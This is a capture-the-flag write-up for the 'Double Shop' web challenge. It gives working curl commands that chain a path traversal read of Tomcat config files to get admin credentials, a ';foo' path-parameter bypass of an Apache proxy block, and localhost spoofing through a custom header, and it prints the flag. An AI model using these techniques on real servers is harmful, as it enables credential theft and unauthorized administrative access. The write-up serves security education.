# Double Shop

**Category:** Web | **Difficulty:** Medium | **Flag:** `srdnlen{d0uble_m1sC0nf_aR3_n0t_fUn}`

## Overview
A vending machine web app running behind a double server setup (Apache httpd reverse proxy + Apache Tomcat) with multiple misconfigurations that chain together to reach the hidden Tomcat Manager.

## Solution

### Step 1: Recon
The site is a static vending machine app. Examining `vendor.js` reveals JSP backend endpoints:
- `/api/checkout.jsp` - POST endpoint for orders
- `/api/receipt.jsp?id=` - file-reading endpoint (hex-encoded in JS as `\x2f\x61\x70\x69\x2f\x72\x65\x63\x65\x69\x70\x74\x2e\x6a\x73\x70\x3f\x69\x64\x3d`)

Hitting `/api/` directly returns a Tomcat 404, confirming Apache Tomcat/9.0.65 behind Apache httpd 2.4.58.

### Step 2: Local File Inclusion
The receipt endpoint has LFI. Reading Tomcat config files:

```bash
# Read credentials
curl "http://doubleshop.challs.srdnlen.it/api/receipt.jsp?id=../../conf/tomcat-users.xml"
# → adm1n:317014774e3e85626bd2fa9c5046142c (manager-gui role)

# Read server config
curl "http://doubleshop.challs.srdnlen.it/api/receipt.jsp?id=../../conf/server.xml"
# → RemoteIpValve with remoteIpHeader="X-Access-Manager"
```

### Step 3: Bypass Apache's Manager Block
Direct access to `/api/manager/html` returns Apache's 403. Using a **Tomcat path parameter** (`manager;foo`) bypasses Apache's path matching while Tomcat still routes to the Manager app:

```bash
curl "http://doubleshop.challs.srdnlen.it/api/manager;foo/html"
# → Tomcat 403 (RemoteAddrValve - localhost only)
```

### Step 4: Bypass RemoteAddrValve
The `server.xml` configures `RemoteIpValve` with a non-standard header `X-Access-Manager` instead of `X-Forwarded-For`. Spoofing localhost through this custom header:

```bash
curl -H "X-Access-Manager: 127.0.0.1" \
     -u "adm1n:317014774e3e85626bd2fa9c5046142c" \
     "http://doubleshop.challs.srdnlen.it/api/manager;foo/html"
```

This returns the full Tomcat Manager page, which lists a deployed webapp at path `/srdnlen{d0uble_m1sC0nf_aR3_n0t_fUn}` — the flag.

## Key Takeaways
- **"Double" hint** referred to the dual-server architecture (Apache httpd + Tomcat) and the misconfigurations in both layers.
- **Path parameter bypass** (`/manager;foo/html`) is a classic technique against Apache httpd proxy rules — Apache sees a different path than Tomcat.
- **LFI in JSP apps** can expose Tomcat config files (`server.xml`, `tomcat-users.xml`, `context.xml`) by traversing to `../../conf/`.
- **Custom RemoteIpValve headers** are security-through-obscurity — always read the actual `server.xml` config when exploiting Tomcat.
- The chain: LFI → credential theft → path parameter proxy bypass → IP spoofing via custom header → flag.
